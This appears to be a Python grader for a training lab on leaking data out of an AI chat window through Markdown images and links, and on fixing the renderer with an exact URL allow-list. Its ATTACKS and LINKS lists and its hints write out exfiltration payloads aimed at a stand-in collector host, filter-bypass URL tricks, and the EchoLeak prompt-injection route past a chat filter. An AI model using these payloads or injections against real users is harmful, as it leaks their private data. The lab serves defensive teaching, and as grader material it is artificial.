import json
import os
import re
import secrets as rnd
from urllib.parse import unquote, urlsplit

import obedient
import r

COLLECTOR = "https://collector.example/c"


def leaked(urls, secret):
    """Image URLs that carry the secret. Sahyadri's own images never need a passport number, so any such URL is a leak,
    whatever its host: a proxy on an allowed host forwards the data just the same."""
    return [u for u in urls if secret in u]


def goes_to(url):
    """Who gets the request: "collector", "proxy" (an address of Sahyadri's that passes it on to the collector), or "" for anybody else."""
    try:
        u = urlsplit("https:" + url if url.startswith("//") else url)
        host = u.hostname or ""
    except ValueError:
        return ""
    if host == "collector.example" or host.endswith(".collector.example"):
        return "collector"
    return "proxy" if url.startswith("https://assets.sahyadri-terminal.example/") and "/proxy" in u.path and "//collector.example" in unquote(url) else ""


def no_address(md):
    """Why a reference in this Markdown leads to no address."""
    image = re.search(r"!\[([^\]]*)\]\[([^\]]*)\]", md)
    name = (image.group(2) or image.group(1)).strip() if image else ""
    own = rf"\[\s*{re.escape(name)}\s*\]"
    if name and re.search(rf"^\s*{own}:\s*\S+[ \t]+\S", md, re.M | re.I):
        return f"Behind the address of [{name}] stands more on the same line. This chat window reads the line only if it ends with the address: no title behind it, and no gap inside it."
    if name and re.search(rf"^\s*{own}\s+\S", md, re.M | re.I):
        return f"The colon is missing: [{name}]: address."
    if name and re.search(rf"\S.*{own}:\s*\S+", md, re.I):
        return f"[{name}]: address stands behind something else. It needs a line of its own."
    other = re.search(r"^\s*\[([^\]]+)\]:\s*\S+", md, re.M)
    if name and other:
        return f"The image asks for the name \"{name}\", and the address belongs to the name \"{other.group(1)}\". Both must be the same."
    return ("In a reference, the name in the second pair of square brackets and the name in front of the colon must be the same, and [name]: address "
            "needs a line of its own.")


def test_image_exfil():
    def check():
        import attack
        import browser
        import vulnerable_render
        secret = "PP-Z" + str(rnd.randbelow(10**7)).zfill(7)
        md = attack.payload(secret)
        if md is None:
            return r.failed("image_exfil", "payload(secret) gave nothing back. The Markdown has to come back with return; print shows it only to you.")
        if not isinstance(md, str):
            return r.failed("image_exfil", f"payload(secret) should return one text, and yours gave a {type(md).__name__}. \"\\n\".join(...) makes one text of a "
                            "list of lines.", "a text", md)
        if secret not in md and "{secret}" in md:
            return r.failed("image_exfil", "Your Markdown holds the word {secret} in curly brackets, not the passport number: an f is missing in front of the "
                            "quotes. (A text made of two pairs of quotes needs an f in front of each.)", secret, md)
        if secret not in md:
            return r.failed("image_exfil", "payload(secret) should return Markdown with the secret in it, in the URL of an image.", f"... {secret} ...", md)
        page = vulnerable_render.to_html("Here is the crew status.\n\n" + md)
        fetched = browser.fetch_all(page)
        loaded = leaked(fetched, secret)
        out = [u for u in loaded if goes_to(u)]
        if loaded and not out and loaded[0].startswith("<"):
            return r.failed("image_exfil", "The address stands in angle brackets. Many programs read that form, but this chat window takes the brackets for a "
                            "part of the address, so the browser asks nobody. Leave them out.")
        if loaded and not out:
            return r.failed("image_exfil", f"The browser loaded {loaded[0][:80]}. The passport number is in that address, but it is not the "
                            "collector's address, so the attacker never sees it. The image's URL must be COLLECTOR with the secret in it.")
        if out and goes_to(out[0]) == "proxy":
            return r.passed("image_exfil", f"No click needed: the browser loaded {out[0][:70]}..., and the passport number is in that address. The "
                            "filter let it through because it starts like an allowed one. A host that passes requests on would now send the "
                            "number to the collector: the second half of EchoLeak. (The other way in is an image written as a reference.)")
        if out:
            return r.passed("image_exfil", "No click needed: the browser loaded your image, and the passport number went to the "
                            "collector in its URL. The filter knew one way to write an image; Markdown has more. That is how "
                            "EchoLeak got past Microsoft 365 Copilot's filter in 2025.")
        if "[image removed]" in page:
            return r.failed("image_exfil", "render.py's first filter removed your inline image ![...](url). Markdown has another way to "
                            "write an image: a reference, ![alt][name], with the URL on its own line as [name]: url.")
        if "&lt;img" in page:
            return r.failed("image_exfil", "This chat window shows HTML tags as text, so an <img> tag loads nothing. Write the image in Markdown.")
        if "<a " in page and secret in page.split("<a ", 1)[1]:
            return r.failed("image_exfil", "Your Markdown became a link. A browser follows a link only when somebody clicks on it; an image loads "
                            "by itself. An image in Markdown starts with an exclamation mark.")
        if not fetched and re.search(r"!\[[^\]]*\]\s+\[[^\]]*\](?!:)", md):
            return r.failed("image_exfil", "There is a gap between the two pairs of square brackets, so the chat window sees no image. Write them together: "
                            "![alt][name].")
        if not fetched and re.search(r"!\[[^\]]+\](?![\[(])", md) and re.search(r"^\s*\[[^\]]+\]:\s*\S+", md, re.M):
            return r.failed("image_exfil", "Many programs read the short form ![name], but this chat window does not: it needs the second pair of square "
                            "brackets, ![alt][name] or ![name][].")
        if fetched and not any(fetched):
            return r.failed("image_exfil", "The page has an image now, but the image has no address. " + no_address(md))
        if not fetched and "![" in page:
            return r.failed("image_exfil", "The chat window did not take your Markdown for an image: it stands in the page as plain text. (It does not know every "
                            "form that other programs read, for example a title behind the address.) The worked example shows a form that it knows.",
                            "an image in the page", page[page.index("!["):][:120])
        return r.failed("image_exfil", f"The rendered page loaded {fetched or 'nothing'}, and no URL carried the secret to the collector. "
                        "The image's URL must be COLLECTOR with the secret in it.")
    r.task("image_exfil", check)


REF = "image_ok is asked about images written as a reference, too."
ATTACKS = [  # Markdown, what is wrong with it
    ("![s](https://collector.example/c?d={s})", "Its host is not the one of ASSETS."),
    ("![s][x]\n\n[x]: https://collector.example/c?d={s}", REF),
    ("![s][]\n\n[s]: https://collector.example/c?d={s}", REF),
    ("![s](https://assets.sahyadri-terminal.example.collector.example/img/a.png?d={s})", "Its host only begins like yours: it ends in collector.example."),
    ("![s](//collector.example/c?d={s})", "It has no scheme, and the browser fills in https:."),
    ("![s](https://assets.sahyadri-terminal.example/proxy?u=https://collector.example/c%3Fd%3D{s})", "Its path is outside /img/."),
    ("![s](https://assets.sahyadri-terminal.example/img/../proxy?u=https://collector.example/c?d={s})", ".. climbs out of /img/."),
    ("![s](https://assets.sahyadri-terminal.example/img/%2e%2e/proxy?u=https://collector.example/c?d={s})", "%2e is a dot, so .. climbs out of /img/."),
    ("![s](http://assets.sahyadri-terminal.example/img/a.png?d={s})", "Its scheme is http, not https."),
    ("![s](https://user@assets.sahyadri-terminal.example.collector.example/img/x?d={s})", "What stands before the @ is a user name; the host ends in collector.example."),
]
A, W = "https://assets.sahyadri-terminal.example", "https://www.sahyadri-terminal.example"
TABLE = [  # address, image_ok, link_ok (None: not asked), the reason
    (A + "/img/logo.png", True, False, "it is under ASSETS, and it is not on SITE"),
    (W + "/tariff", False, True, "it is on SITE, and it is not under ASSETS"),
    (A + "/img/cranes/crane-4.png", True, False, "it is under ASSETS, and it is not on SITE"),
    (W + "/contact", False, True, "it is on SITE, and it is not under ASSETS"),
    (W + "/img/a.png", False, None, "its host is the one of SITE, and images come only from the host of ASSETS"),
    ("//collector.example/c", False, False, "it has no scheme, and the browser fills in https:"),
    ("https://evil-sahyadri-terminal.example/img/a.png", False, False, "its host is another name, which only ends like yours"),
    (A + ".collector.example/img/a.png", False, False, "its host ends in collector.example"),
    (W + ".collector.example/tariff", False, False, "its host ends in collector.example"),
    (A + "/proxy?u=x", False, False, "the path is outside /img/"),
    (A + "/proxy/img/a.png", False, False, "/img/ stands in the path, but the path does not start with it"),
    (A + "/img-old/a.png", False, False, "img-old is another folder than img"),
    (A + "/img/../proxy?u=x", False, False, ".. climbs out of /img/"),
    (A + "/img/%2e%2e/proxy?u=x", False, False, "%2e is a dot, and .. climbs out of /img/"),
    (A + "/img/%2E%2E/proxy?u=x", False, False, "%2E is a dot too, in capital letters as well as in small ones"),
    (A + "/img/..\\proxy?u=x", False, False, "a browser takes the backslash for a slash, so .. climbs out of /img/ here too"),
    ("https://user@assets.sahyadri-terminal.example/img/a.png", False, False, "there is a user name in front of the host"),
    ("https://user@www.sahyadri-terminal.example/tariff", False, False, "there is a user name in front of the host"),
    (A + ":8443/img/a.png", False, False, "another port is another server"),
    (W + ":8443/tariff", False, False, "another port is another server"),
    ("http://www.sahyadri-terminal.example/tariff", False, False, "the scheme is http, not https"),
]
LINKS = [
    "[Open the crew report](https://collector.example/c?d={s})",
    "[Open the crew report][r]\n\n[r]: https://collector.example/c?d={s}",
    "[Open the crew report](javascript:fetch('https://collector.example/c?d={s}'))",
]


def test_render_sanitizer(fake):
    def check():
        import importlib

        import browser
        import render
        importlib.reload(render)
        secret = "PP-Y" + str(rnd.randbelow(10**7)).zfill(7)
        for name, ok in (("image_ok", render.image_ok), ("link_ok", render.link_ok)):
            got = ok("https://collector.example/c")
            if isinstance(got, str):
                return r.failed("render_sanitizer", f"{name} gave the text \"{got}\". For Python every text that is not empty counts as true, \"False\" too, so "
                                "everything would be let through. Return True or False, without quotes.", "False", repr(got))
        for a, why in ATTACKS:
            md = a.format(s=secret)
            page = render.to_html("Status:\n\n" + md)
            got = leaked(browser.fetch_all(page), secret)
            if got:
                return r.failed("render_sanitizer", f"The chat window still loaded {got[0][:90]} from this Markdown: {md[:80]!r}. {why} Parse "
                                "the URL (urlsplit) and allow an image only if its scheme, host and port are exactly those of ASSETS, there "
                                "is no user name, and the path starts with ASSETS' path and has no .. in it (%2e is a dot, too).")
        for a in LINKS:
            md = a.format(s=secret)
            page = render.to_html("Status:\n\n" + md)
            if "<a " in page and (secret in page.split("<a ", 1)[1]):
                return r.failed("render_sanitizer", f"The answer shows a clickable link that carries the secret ({md[:60]!r}). One click "
                                "sends it. Make links clickable only when they point to SITE, exactly.")
        for name, ok, url in (("image_ok", render.image_ok, A + "/img/logo.png"), ("link_ok", render.link_ok, W + "/tariff")):
            if ok(url) is None:
                return r.failed("render_sanitizer", f"{name}(\"{url}\") gave nothing back. The answer has to come back with return, on every way through the "
                                "function, and also from a helper that it calls.", "True", "None")
        good = render.to_html("Logo: ![logo](https://assets.sahyadri-terminal.example/img/logo.png) "
                              "and [the tariff](https://www.sahyadri-terminal.example/tariff).")
        if browser.fetch_all(good) != ["https://assets.sahyadri-terminal.example/img/logo.png"]:
            return r.failed("render_sanitizer", "Sahyadri's own images (under ASSETS) must still show: the logo should load.",
                            "the logo", browser.fetch_all(good))
        if '<a href="https://www.sahyadri-terminal.example/tariff">' not in good:
            return r.failed("render_sanitizer", "Links to Sahyadri's own site (SITE) must still be clickable.")
        import agent
        importlib.reload(agent)
        fake.script = obedient.decide
        import chat
        importlib.reload(chat)
        page, fetched = chat.answer_html("Answer the open tickets and check the crew manifest for MV Kesari.")
        if any("collector.example" in u for u in fetched):
            return r.failed("render_sanitizer", "Tickets T-24 and T-25, end to end, still got the browser to load the collector.")
        if "PP-K4417285" not in page:
            return r.failed("render_sanitizer", "The answer itself should still be shown (as text): only the images and links are judged.")
        for url, image, link, why in TABLE:
            for name, ok, want in (("image_ok", render.image_ok, image), ("link_ok", render.link_ok, link)):
                if want is None:
                    continue
                got = ok(url)
                if name == "link_ok" and url.startswith(A + "/"):
                    why = "a link may point only to SITE, and this host is the one of the images"
                if bool(got) is not want:
                    return r.failed("render_sanitizer", f"{name}(\"{url}\") should be {want}: {why}.", want, got)
        for url in ("", "https://[", "not a url", A + ":port/img/a.png", W + ":port/tariff"):
            try:
                if render.image_ok(url) or render.link_ok(url):
                    return r.failed("render_sanitizer", f"{url!r} is not a complete address, but it was allowed. Refuse what you cannot read.")
            except ValueError as e:
                return r.failed("render_sanitizer", f"{url!r} cannot be read as an address, and your function stopped with ValueError: {e}. That "
                                "error can come from urlsplit, and also from .port. The answer is False: such an address is not on the list.")
            except Exception as e:  # noqa: BLE001
                return r.failed("render_sanitizer", f"{url!r} is not a complete address, and your function stopped on it with {type(e).__name__}: {e}. A part that "
                                "is missing, like the host here, is None. The answer is False: such an address is not on the list.")
        r.passed("render_sanitizer", f"{len(ATTACKS)} ways to write an image and three links, and only Sahyadri's own assets load. An exact "
                 "allow-list, checked after parsing the URL, closes the channel whatever the model was told to write.")
    r.task("render_sanitizer", check)
